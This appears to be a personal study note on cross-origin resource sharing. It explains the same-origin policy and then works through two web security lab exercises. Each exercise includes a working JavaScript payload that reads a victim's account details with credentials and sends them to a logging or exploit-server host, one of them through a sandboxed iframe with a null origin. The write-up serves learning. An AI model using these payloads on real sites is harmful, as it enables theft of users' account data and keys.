# Cross-origin resource sharing (CORS)

### What is CORS (cross-origin resource sharing)? <a href="#what-is-cors-cross-origin-resource-sharing" id="what-is-cors-cross-origin-resource-sharing"></a>

Cross-origin resource sharing (CORS) is a browser mechanism which enables controlled access to resources located outside of a given domain. It extends and adds flexibility to the same-origin policy (SOP). However, it also provides potential for cross-domain attacks, if a website's CORS policy is poorly configured and implemented. CORS is not a protection against cross-origin attacks such as cross-site request forgery (CSRF).

### Same-origin policy <a href="#same-origin-policy" id="same-origin-policy"></a>

The same-origin policy is a restrictive cross-origin specification that limits the ability for a website to interact with resources outside of the source domain.&#x20;

By default, browsers enforce the **Same-Origin Policy (SOP)**: JavaScript running on website A is not permitted to read response data from website B if the two sites have different **Origins**.

An **Origin** is defined by three components:

* **Scheme (Protocol):** e.g., `http` / `https`
* **Hostname (Domain name):** e.g., `example.com` vs. `api.example.com`
* **Port:** e.g., `:80` vs. `:8080`

> If any **one** of these three components differs, the browser considers the origins to be different ("cross-origin"). Differences in the path (e.g., `/a` vs. `/b`) do not constitute a different origin.

## Example with lab cors

1. CORS vulnerability with basic origin reflection

* This lab has vulnerability in CORS, when i modify origin to another the website also accept.

<figure><img src=".gitbook/assets/image.png" alt=""><figcaption></figcaption></figure>

* So we can attack from every web&#x20;
* The payload:

```shellscript
<script>
    var x = new XMLHttpRequest();
    x.onload = guiVeLog;
    x.open('get', 'https://0a75001103f6d5bb81f7397800cb0072.web-security-academy.net/accountDetails', true);
    x.withCredentials = true;
    x.send();

    function guiVeLog() {
        location = '/log?key=' + this.responseText;
    }
</script>
```

* We can see the content in access log, decode and see api

2. CORS vulnerability with trusted null origin

* When in lab, i also try send origin with different context in repeater, server also response 200 ok, but it not response with Access-Control-Allow-Origin. So in the real browsers, it also be blocked. When i try origin: null, the access-control-allow-origin has response null too.
* Origin not null

<figure><img src=".gitbook/assets/image (2).png" alt=""><figcaption></figcaption></figure>

* Origin null: valid

<figure><img src=".gitbook/assets/image (3).png" alt=""><figcaption></figcaption></figure>

* So we need to embed a script into a sandbox attribute in iframe to get the origin null. The payload:

```shellscript
<iframe sandbox="allow-scripts allow-top-navigation allow-forms" srcdoc="<script>
    var req = new XMLHttpRequest();
    req.onload = reqListener;
    req.open('get','https://0a42001f0389c6ea806ebcee00de00b2.web-security-academy.net/accountDetails',true);
    req.withCredentials = true;
    req.send();
    function reqListener() {
        location='https://exploit-0abf001b03e0c65980e3bba401420090.exploit-server.net/log?key='+encodeURIComponent(this.responseText);
    };
</script>"></iframe>
```

3.
